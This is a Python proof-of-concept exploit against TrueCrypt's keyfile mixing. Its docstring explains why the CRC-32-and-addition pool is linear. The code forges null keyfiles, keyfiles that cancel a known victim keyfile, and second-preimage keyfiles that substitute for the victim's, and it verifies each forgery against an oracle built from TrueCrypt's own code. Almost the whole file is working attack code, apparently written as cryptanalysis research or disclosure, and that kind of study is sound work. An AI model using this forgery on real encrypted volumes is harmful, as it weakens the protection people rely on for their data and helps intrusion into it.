#!/usr/bin/env python3
"""
Keyfile forgery against TrueCrypt's keyfile mixing (4.0 - 7.2; identical algorithm in every release).

Each keyfile byte updates a CRC-32 register and the 4 register bytes are *added mod 256* into a
64-byte pool; all keyfiles add into the same pool, and the pool is added byte-wise to the password.
No cryptographic hash is involved, so the pool is a linear-algebra object:

  * Take 32-byte "loops" (two passes over the pool): 28 arbitrary bytes + 4 bytes that steer the
    CRC register back to its start value. A loop adds a fixed vector V to the pool and leaves
    the register unchanged, so loops can be concatenated freely and their vectors simply add up
    (mod 256). (One-pass 16-byte loops do not work: their last word is always the start value.)
  * Any loop repeated 256 times contributes 0: an 8 KiB "null keyfile".
  * With ~80 random loops the vectors span (Z/256)^64, so ANY target pool value is reached by
    solving a 64 x m linear system mod 256.

Experiments, each verified with the unmodified 7.1a Keyfile::ApplyListToPassword (tc_oracle):
  K1 null keyfile        password + {forged}          == password alone
  K2 cancel a keyfile    password + {victim, forged}  == password alone
  K3 second preimage     password + {forged}          == password + {victim}
  control                password + {random file}     != any of the above

usage: keyfile_forgery.py /path/to/tc_oracle [trials] [seed]
"""
import os
import random
import subprocess
import sys
import tempfile
import zlib

ORACLE = sys.argv[1]
TRIALS = int(sys.argv[2]) if len(sys.argv) > 2 else 25
SEED = int(sys.argv[3]) if len(sys.argv) > 3 else 1
rng = random.Random(SEED)

POOL = 64
TABLE = [zlib.crc32(bytes([i ^ 0xFF])) ^ 0xFF000000 for i in range(256)]  # standard reflected CRC-32 table
TOP = {t >> 24: i for i, t in enumerate(TABLE)}
INIT = 0xFFFFFFFF


def step(state, byte):
    return TABLE[(state ^ byte) & 0xFF] ^ (state >> 8)


def pool_of(data):
    """Pool contribution of one keyfile (same arithmetic as Keyfile::Apply)."""
    pool, state, pos = [0] * POOL, INIT, 0
    for b in data[: 1024 * 1024]:
        state = step(state, b)
        for shift in (24, 16, 8, 0):
            pool[pos] = (pool[pos] + (state >> shift)) & 0xFF
            pos = (pos + 1) % POOL
    return pool, state


def steer(state, target):
    """4 bytes that move the CRC register from `state` to `target`."""
    x = target
    for _ in range(4):
        i = TOP[x >> 24]
        x = ((x ^ TABLE[i]) << 8 | i) & 0xFFFFFFFF
    return (x ^ state).to_bytes(4, "little")


def make_loop():
    body = rng.randbytes(28)
    state = INIT
    for b in body:
        state = step(state, b)
    loop = body + steer(state, INIT)
    vec, end = pool_of(loop)
    assert end == INIT
    return loop, vec


def solve_mod256(cols, target):
    """Find n with sum_i n[i]*cols[i] == target (mod 256). cols: list of 64-vectors."""
    m = len(cols)
    rows = [[cols[j][r] for j in range(m)] + [target[r]] for r in range(POOL)]
    pivots = []
    for r in range(POOL):
        pc = next((j for j in range(m) if rows[r][j] & 1 and j not in pivots), None)
        if pc is None:
            return None  # no invertible pivot with these loops; caller retries with new ones
        inv = pow(rows[r][pc], -1, 256)
        rows[r] = [(x * inv) & 0xFF for x in rows[r]]
        for q in range(POOL):
            if q != r and rows[q][pc]:
                f = rows[q][pc]
                rows[q] = [(a - f * b) & 0xFF for a, b in zip(rows[q], rows[r])]
        pivots.append(pc)
    n = [0] * m
    for r, pc in enumerate(pivots):
        n[pc] = rows[r][m]
    return n


def forge(target):
    """Keyfile whose pool contribution equals `target`."""
    for _ in range(20):
        loops = [make_loop() for _ in range(80)]
        n = solve_mod256([v for _, v in loops], target)
        if n is not None:
            break
    else:
        raise RuntimeError("no solution found")
    data = b"".join(loop * k for (loop, _), k in zip(loops, n))
    assert pool_of(data)[0] == list(target)
    return data


def effective_password(password, paths):
    out = subprocess.run([ORACLE, "keyfile", password.hex() or "-", *paths],
                         stdout=subprocess.PIPE, check=True).stdout
    return out.decode().strip()


def run():
    k1 = k2 = k3 = ctrl = 0
    sizes = []
    with tempfile.TemporaryDirectory() as d:
        def put(name, data):
            p = os.path.join(d, name)
            with open(p, "wb") as f:
                f.write(data)
            return p

        for t in range(TRIALS):
            password = rng.randbytes(rng.randrange(1, 40))
            victim = put("victim.key", rng.randbytes(rng.randrange(64, 4096)))
            rnd = put("random.bin", rng.randbytes(1024))
            baseline = effective_password(password, [victim])
            # "password alone" as TrueCrypt sees it once any keyfile is involved: padded to 64 bytes
            alone = (password + bytes(POOL - len(password))).hex()

            # K1: any loop x256
            null = put("null.key", make_loop()[0] * 256)
            k1 += effective_password(password, [null]) == alone

            # K2: attacker knows (can read) the victim keyfile and drops a file next to it
            vpool, _ = pool_of(open(victim, "rb").read())
            cancel_data = forge([(-x) & 0xFF for x in vpool])
            cancel = put("cancel.key", cancel_data)
            k2 += effective_password(password, [victim, cancel]) == alone

            # K3: a different file that is interchangeable with the victim keyfile
            twin_data = forge(vpool)
            twin = put("twin.key", twin_data)
            k3 += (effective_password(password, [twin]) == baseline) and twin_data != open(victim, "rb").read()
            sizes.append(len(twin_data))

            ctrl += effective_password(password, [rnd]) in (alone, baseline)

    print(f"trials: {TRIALS}, rng seed: {SEED}")
    print(f"K1 null keyfile (8192 bytes)        : {k1}/{TRIALS}")
    print(f"K2 cancel a known keyfile           : {k2}/{TRIALS}")
    print(f"K3 second preimage of a keyfile     : {k3}/{TRIALS}   (forged size {min(sizes)}-{max(sizes)} bytes)")
    print(f"control: random file matches        : {ctrl}/{TRIALS}")
    ok = (k1, k2, k3, ctrl) == (TRIALS, TRIALS, TRIALS, 0)
    print("RESULT:", "all forgeries accepted by the real keyfile code; control never matches" if ok else "UNEXPECTED")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(run())
